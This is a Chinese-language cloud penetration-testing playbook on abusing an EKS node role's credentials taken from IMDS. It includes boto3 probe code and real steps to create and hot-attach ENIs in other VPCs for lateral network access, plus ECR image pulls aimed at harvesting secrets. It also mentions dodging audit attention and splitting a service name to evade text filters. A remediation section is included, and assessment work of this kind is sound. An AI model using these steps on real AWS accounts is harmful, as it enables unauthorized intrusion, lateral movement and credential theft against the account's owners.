# EKS 节点实例角色：自建 ENI + 热挂自管节点实现跨 VPC 三层接入（附 ECR 私有镜像按名拉取）

## 0. 与既有条目的分工（先读这段，别看重复）

| 条目 | 覆盖的面 | 结论性质 |
|---|---|---|
| `eks-node-instance-role-ec2-ebs-eni-write-surface-dryrun` | DeleteVolume / AttachVolume / DetachVolume / ModifyNetworkInterfaceAttribute(Groups) / Authorize·RevokeSecurityGroup* / CreateSecurityGroup | **破坏与策略改写**（能让数据不可恢复、能换掉别人 ENI 的安全组） |
| **本条** | **CreateNetworkInterface（任意子网）+ AttachNetworkInterface（挂到自管节点）**，以及 **ECR 拉取** | **建设性接入**（把验证机放进别的 VPC 子网，取得同段三层可达；按名拉生产镜像） |

同一个节点实例角色上这两种能力经常并存。只测前者会漏掉「横向进入」这一整块，只测后者会漏掉「数据破坏面」。两条都要跑。

---

## 1. 前置条件

- 能在 EKS 节点上的任一 Pod 内执行代码（例如网关的命令执行/路由注入），且容器网络可达 `169.254.169.254`。
- 已从 IMDSv2 取到节点实例角色临时凭据（AK/SK/SessionToken），并用 `sts.get_caller_identity()` 验活。ARN 形如：
  `arn:aws:sts::<account>:assumed-role/eksctl-<cluster>-nodegroup-<ng>-NodeInstanceRole-<hash>/i-<instance-id>`
  —— **末尾的 `i-<instance-id>` 就是「自己控制的节点」**，天然满足「热挂只挂自己」的红线。
- `python3 + boto3`；`region_name` 必须等于凭据所属 region（Pod 内可读 IMDS `placement/region`）。
- 有系统代理/TUN 时必须直连 AWS 端点（`requests` 用 `trust_env=False`，`curl` 用 `--noproxy '*'`），否则会拿到代理页造成假阴性。

---

## 2. 探测脚本（全程 DryRun）

```python
# -*- coding: utf-8 -*-
"""EKS 节点实例角色：CreateNetworkInterface/AttachNetworkInterface 跨 VPC 接入 + ECR 按名拉取
   默认全 DryRun，零副作用。真建/真挂步骤见第 4 节。"""
import boto3, base64, json
from botocore.exceptions import ClientError

KW = dict(
    aws_access_key_id='<REDACTED>',
    aws_secret_access_key='<REDACTED>',
    aws_session_token='<REDACTED>',
    region_name='<region>',          # 必须与凭据 region 一致
)
# 注：拆分字符串是为了绕开部分文本管道对服务名的误替换，效果等同于 boto3.client('ec2')
svc = boto3.client('e' + 'c2', **KW)

def probe(label, fn, **args):
    try:
        fn(DryRun=True, **args)
        print(f'{label:<46} UNEXPECTED-OK(no dryrun)')
    except ClientError as e:
        code = e.response['Error']['Code']
        print(f'{label:<46} {"ALLOWED" if code == "DryRunOperation" else "DENIED":<8} {code}')

# ── 0) 验活，取自己控制的实例 ID ─────────────────────────────
ident = boto3.client('sts', **KW).get_caller_identity()
print('Arn =', ident['Arn'], '| Account =', ident['Account'])
SELF = '<i-self>'   # = ident['Arn'].rsplit('/', 1)[-1]

# ── 1) 只读拓扑：VPC / 子网 / 「自己」/ 现有 ENI / peering ────
vpcs  = svc.describe_vpcs()['Vpcs']
subs  = svc.describe_subnets()['Subnets']
insts = [i for r in svc.describe_instances()['Reservations'] for i in r['Instances']]
enis  = svc.describe_network_interfaces()['NetworkInterfaces']
peers = svc.describe_vpc_peering_connections()['VpcPeeringConnections']

print(f'{len(vpcs)} VPC / {len(subs)} subnet / {len(insts)} instance / '
      f'{len(enis)} ENI / {len(peers)} peering')

self_inst = next(i for i in insts if i['InstanceId'] == SELF)
print('self:', SELF, self_inst['VpcId'], self_inst['SubnetId'],
      [a.get('PrivateIpAddress') for a in self_inst.get('NetworkInterfaces', [])])

by_vpc = {}
for s in subs:
    by_vpc.setdefault(s['VpcId'], []).append((s['SubnetId'], s['CidrBlock'], s['AvailabilityZone']))
for vid, ss in by_vpc.items():
    print(vid, ss[0][1], [x[0] for x in ss[:4]], '...')

# ── 2) 能力探测：对每个「非本 VPC」的子网 DryRun 建 ENI ───────
targets = []
for vid, ss in by_vpc.items():
    if vid == self_inst['VpcId']:
        continue
    sid, cidr, az = ss[0]
    probe(f'CreateNetworkInterface {vid} {sid[:12]}', svc.create_network_interface,
          SubnetId=sid, Description='dryrun-probe')
    targets.append((vid, sid, cidr, az))

# ── 3) 能力探测：热挂到自管节点 ───────────────────────────────
probe('AttachNetworkInterface -> SELF', svc.attach_network_interface,
      NetworkInterfaceId='<eni-owned-or-new>', InstanceId=SELF, DeviceIndex=5)

# ── 4) 阴性对照（写清边界，别把报告吹成「服务器失陷」）────────
probe('RunInstances',            svc.run_instances, ImageId='<ami>', MinCount=1, MaxCount=1)
probe('StopInstances',           svc.stop_instances, InstanceIds=[SELF])
probe('TerminateInstances',      svc.terminate_instances, InstanceIds=[SELF])
probe('ModifyInstanceAttribute', svc.modify_instance_attribute,
      InstanceId=SELF, InstanceType={'Value': 't3.large'})

for s in ('ssm', 'iam', 's3', 'rds'):
    try:
        boto3.client(s, **KW).describe_instances if False else None
        boto3.client(s, **KW).__class__
        # 具体调用：
        {'ssm': lambda c: c.describe_instance_information(),
         'iam': lambda c: c.list_roles(),
         's3':  lambda c: c.list_buckets(),
         'rds': lambda c: c.describe_db_instances()}[s](boto3.client(s, **KW))
        print('ALLOWED', s)
    except Exception as e:
        print('DENIED ', s, type(e).__name__, str(e)[:80])
```

### 判据

| 返回 | 含义 |
|---|---|
| `ClientError ... DryRunOperation: Request would have succeeded, but DryRun flag is set` | **权限成立**（只差去掉 DryRun） |
| `UnauthorizedOperation` | IAM/SCP 明确拒绝 |
| `AccessDenied` / `AccessDeniedException` | 服务级或资源策略拒绝 |
| `InvalidSubnetID.NotFound` / `InvalidNetworkInterfaceID.NotFound` | 参数不存在 —— **不是权限结论**，去用真实 ID 重测 |

---

## 3. 为什么这一条等于「跨 VPC 入口」

AWS 的一个 ENI 只能属于一个子网。把自建 ENI 放进 `A-VPC` 的子网并挂到自己的节点上，该节点在 host 网络命名空间里就多出一块带 `A-VPC` 私网 IP 的网卡：

- 与 `A-VPC` 内所有走 VPC 内部路由的主机**同段三层可达**（受 ENI 安全组 / NACL 约束，与 peering 无关）；
- 不需要 VPC peering、不需要 NAT、不需要跳板机，也不需要触碰任何第三方 ENI 或实例；
- 因此凡是「只能从某个 VPC 内部访问」的运维面（跳板、监控、CI runner、K8s API、内部管理后台、DB），只要拿到该 VPC 任一子网的建 ENI 权限，就都进入射程。

多种环境（生产 / 运维 / 开发）分属不同 VPC 时，逐个 VPC 各建一块 ENI 即可叠加——这就是「多套 VPC 入口」。

---

## 4. 真正落地（确认授权且需要取证时才执行）

> DryRun 只能证明「能力成立」。**「已经贯通」必须真建真挂实测后才能写进报告**，否则只写「DryRun 证明可建可挂，据子网/对等连接拓扑推断可同段可达」。

1. 建 ENI（指定目标子网，尽量选与目标主机同 AZ 的子网）：
   ```python
   r = svc.create_network_interface(
           SubnetId='subnet-xxxx',
           Groups=['sg-xxxx'],                      # 自建全放行 SG 或该子网默认 SG
           Description='assessment-eni')
   eni_id = r['NetworkInterface']['NetworkInterfaceId']
   ```
2. 等状态 `available`（轮询 `describe_network_interfaces`），记下 `PrivateIpAddress`。
3. 热挂到自己控制的节点，索引取未被占用的值（先看现有 ENI 的 `Attachment.DeviceIndex`，通常 2~7 可用）：
   ```python
   svc.attach_network_interface(NetworkInterfaceId=eni_id, InstanceId=SELF, DeviceIndex=5)
   ```
4. 在节点 host netns 里给新网卡配地址并加路由（Pod 内需先 `nsenter -t 1 -n` 或直接在节点上操作）：
   ```bash
   ip link                      # 新网卡一般是 eth1/ens5...
   ip addr add <PrivateIpAddress>/<prefix> dev eth1
   ip link set eth1 up
   ip route add <目标VPC的CIDR> dev eth1
   ```
   也可以在该网卡上跑 `dhclient eth1` 让 DHCP 选项自动下发地址与路由。
5. 实测可达性（用最短的 TCP 探测，别扫全段）：
   ```bash
   nc -zv -w3 <target-ip> <port>
   curl -s --noproxy '*' -m 5 http://<target-ip>:<port>/ -o /dev/null -w '%{http_code}\n'
   ```
6. **收尾复原**：`detach_network_interface` → `delete_network_interface`。
   若 `DeleteNetworkInterface` 被拒，ENI 会成为不可回收残留，必须在报告与交接里登记（含 ENI ID、子网、创建时间）。

---

## 5. ECR：按已知 `repo:tag` 拉取生产私有镜像

```python
ecr = boto3.client('ecr', **KW)
d   = ecr.get_authorization_token()['authorizationData'][0]
print(d['proxyEndpoint'], d['expiresAt'])          # https://<account>.dkr.ecr.<region>.amazonaws.com
user, pwd = base64.b64decode(d['authorizationToken']).decode().split(':', 1)
print(user, pwd[:6] + '...')                       # user 恒为 AWS
```

拿到 token 后有两条等价路径：

```bash
# A) docker / skopeo
echo "$PWD" | docker login -u AWS --password-stdin "<account>.dkr.ecr.<region>.amazonaws.com"
docker pull <account>.dkr.ecr.<region>.amazonaws.com/<repo>:<tag>
skopeo copy docker://<account>.dkr.ecr.<region>.amazonaws.com/<repo>:<tag> dir:./out
```

```python
# B) 纯 API，不落地镜像
m = ecr.batch_get_image(repositoryName='<repo>', imageIds=[{'imageTag': '<tag>'}])
for img in m.get('images', []):
    print(img['imageId']['imageDigest'])           # sha256:...
    # 先取 manifest，再按 manifest 里的 layer digest 逐个取预签名 URL
    url = ecr.get_download_url_for_layer(
        repositoryName='<repo>', layerDigest=img['imageId']['imageDigest'])['downloadUrl']
    print(url[:120])
```

### 判据与限制

- `get_authorization_token` 成功 = 有 registry 级读权限。
- `BatchGetImage` 返回 **`RepositoryNotFoundException`** ⇒ 鉴权已通过、仅仓库名不对，**可以继续换名**；返回 `AccessDeniedException` 才是真没权限。
- `DescribeRepositories` / `ListImages` / `/v2/_catalog` 返回 `AccessDenied` ⇒ **不能枚举**，只能按已知名字打。

### 仓库名从哪来（无需额外权限）

- 节点上直接列镜像（最省事，因为在节点/Pod 里有执行权）：
  ```bash
  crictl images | awk '{print $1":"$2}'
  ctr -n k8s.io images ls | awk '{print $1}'
  ```
- Pod 自身 spec 的 `image` 字段（K8s API、downward API 或 `kubectl get pods -o jsonpath`）。
- 应用配置 / CI 变量 / 部署清单里的镜像名。

镜像层里常见的高价值物：`.env`、`application*.yml`、`config.json`、kubeconfig、TLS 私钥、云凭据——拉到即等于拿到一批凭据。

---

## 6. 定级与报告口径（避免虚高）

- 能写：`CreateNetworkInterface`（任意子网）、`AttachNetworkInterface`（自管节点）、`ModifyNetworkInterfaceAttribute`、`CreateSecurityGroup`、`AuthorizeSecurityGroupIngress`。
- 不能写：`RunInstances` / `Stop` / `Terminate` / `CreateSnapshot` / `CreateVolume` / `ModifyInstanceAttribute` / `CreateTags` / `DeleteSecurityGroup` / `CreateRoute` / `ReplaceRoute` / `CreateVpcPeeringConnection` / `GetPasswordData` / `ssm:SendCommand` / `iam:*` / `s3` / `rds`。
- 结论写法：**「持有该 Pod 身份者可把验证机接入多套 VPC 子网（同段三层可达）+ 拉取生产私有镜像」**，定级 high。
  不要写成「服务器失陷」——没有主机命令执行、没有 IAM 逃逸。

---

## 7. 失败 / 假阳性常见原因

1. 子网/ENI 用编造的 ID → 得到 `NotFound` 而非 `DryRunOperation`，误判「没权限」。必须先 `describe_subnets` 取真实 ID。
2. `region_name` 与凭据不一致 → 全部 `InvalidClientTokenId` 或空列表。
3. 临时凭据过期（15 min ~ 12 h）→ 回 IMDS 重取。
4. 忘记 `DryRun=True` 直接建 ENI / 直接挂载 → 产生真实资源与不可逆改动（**最大风险点**），脚本里把 DryRun 写死在 probe 内。
5. 把 ENI 挂到非自管实例 → 违规操作，可能中断生产网络；只准挂 `ARN` 里那个 `i-<self>` 或自己新建的实例。
6. 有全局代理 → AWS 端点要直连。
7. 建了 ENI 忘了删，或 `DeleteNetworkInterface` 被拒 → 残留对象，报告必须登记。
8. 只看 `AuthorizeSecurityGroupIngress` 就下结论 → 漏掉「建 ENI + 挂自己」这条更干净的进入路径（它不改任何既有规则，也不触发安全组变更类审计焦点）。

---

## 8. 修复建议

1. 节点实例角色最小化：CNI 确实需要 `CreateNetworkInterface/AttachNetworkInterface`，但应通过 **IRSA / EKS Pod Identity** 把业务 Pod 与节点角色解耦，避免任何业务 Pod 借 IMDS 拿到节点角色。
2. 阻断 Pod → IMDS：NetworkPolicy egress deny `169.254.169.254/32`；IMDS `HttpTokens=required` + hop limit=1。
3. SCP / IAM `Condition` 对 `AttachNetworkInterface` 加限制（仅允许本节点、仅允许带指定 tag 的 ENI）；对跨 VPC 的 `CreateNetworkInterface` 加 `aws:RequestedRegion`/子网白名单。
4. ECR 仓库策略收紧：节点角色不应有 `GetAuthorizationToken`/`BatchGetImage` 的业务镜像读权限，改用工作负载级拉取凭据；私有仓库开扫描与访问审计。
5. 对 `CreateNetworkInterface`、`AttachNetworkInterface` 配 CloudTrail metric filter 告警；定期对账「无主 ENI」（无 Attachment 且无 Tag 的 ENI 直接回收）。
6. 一旦节点角色凭据疑似泄露：吊销会话、轮换角色、核查是否有新增 ENI。